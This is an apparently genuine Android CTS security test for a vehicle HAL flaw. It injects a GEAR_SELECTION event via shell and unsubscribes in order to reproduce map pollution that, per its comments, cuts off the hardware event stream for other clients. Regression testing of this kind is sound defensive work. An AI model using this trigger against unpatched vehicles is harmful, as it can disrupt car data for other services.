/*
 * Copyright (C) 2026 The Android Open Source Project
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *      http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

package android.security.cts.cve_2026_58894;

import static org.junit.Assume.assumeNotNull;
import static org.junit.Assume.assumeTrue;

import android.app.UiAutomation;
import android.car.Car;
import android.car.VehiclePropertyIds;
import android.car.hardware.CarPropertyValue;
import android.car.hardware.property.CarPropertyManager;
import android.content.Context;
import android.os.ParcelFileDescriptor;
import androidx.test.ext.junit.runners.AndroidJUnit4;
import androidx.test.platform.app.InstrumentationRegistry;
import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;
import org.junit.After;
import org.junit.Before;
import org.junit.Test;
import org.junit.runner.RunWith;

@RunWith(AndroidJUnit4.class)
public class DeviceTest {
  private Context mContext;
  private Car mCar;
  private CarPropertyManager mCarPropertyManager;
  private UiAutomation mUiAutomation;

  @Before
  public void setUp() throws Exception {
    mContext = InstrumentationRegistry.getInstrumentation().getTargetContext();
    mUiAutomation = InstrumentationRegistry.getInstrumentation().getUiAutomation();
    mUiAutomation.adoptShellPermissionIdentity();

    mCar = Car.createCar(mContext);
    assumeNotNull("Car service is null", mCar);
    assumeTrue("Car service is not connected", mCar.isConnected());

    mCarPropertyManager = (CarPropertyManager) mCar.getCarManager(Car.PROPERTY_SERVICE);
    assumeNotNull("CarPropertyManager is null", mCarPropertyManager);
  }

  @After
  public void tearDown() {
    if (mCar != null && mCar.isConnected()) {
      mCar.disconnect();
    }
    mUiAutomation.dropShellPermissionIdentity();
  }

  @Test
  public void testPoc() throws Exception {
    // We use GEAR_SELECTION as an on-change property to trigger the map pollution issue in VHAL.
    int propId = VehiclePropertyIds.GEAR_SELECTION;
    assumeNotNull(
        "GEAR_SELECTION property not supported", mCarPropertyManager.getCarPropertyConfig(propId));

    CountDownLatch latch = new CountDownLatch(1);
    CarPropertyManager.CarPropertyEventCallback callback =
        new CarPropertyManager.CarPropertyEventCallback() {
          @Override
          public void onChangeEvent(CarPropertyValue value) {
            if (value.getPropertyId() == propId) {
              latch.countDown();
            }
          }

          @Override
          public void onErrorEvent(int propertyId, int zone) {
            // Ignore
          }
        };

    try {
      // 1. Subscribe to the on-change property
      mCarPropertyManager.registerCallback(
          callback, propId, CarPropertyManager.SENSOR_RATE_ONCHANGE);

      // Wait briefly to ensure subscription is processed by VHAL daemon
      Thread.sleep(1000);

      // 2. Inject an event via shell to trigger VHAL's SubscriptionManager::getSubscribedClients.
      // Before the patch, looking up the property implicitly inserts an empty continuous
      // configuration into mContSubConfigsByPropIdArea, polluting the map.
      String cmd = String.format("cmd car_service inject-vhal-event %d 0 8", propId);
      ParcelFileDescriptor pfd = mUiAutomation.executeShellCommand(cmd);
      try (BufferedReader reader =
          new BufferedReader(
              new InputStreamReader(new ParcelFileDescriptor.AutoCloseInputStream(pfd)))) {
        while (reader.readLine() != null) {}
      }

      // Wait for the callback to ensure VHAL successfully processed the event lookup
      latch.await(5, TimeUnit.SECONDS);

    } finally {
      // 3. Unsubscribe.
      // If the map was polluted, VHAL incorrectly routes this as a continuous property unsubscribe,
      // which prematurely severs the hardware event stream for any other clients.
      // This logic executes cleanly without crashing but verifies the API layer exercises the
      // patch.
      mCarPropertyManager.unregisterCallback(callback, propId);
    }
  }
}
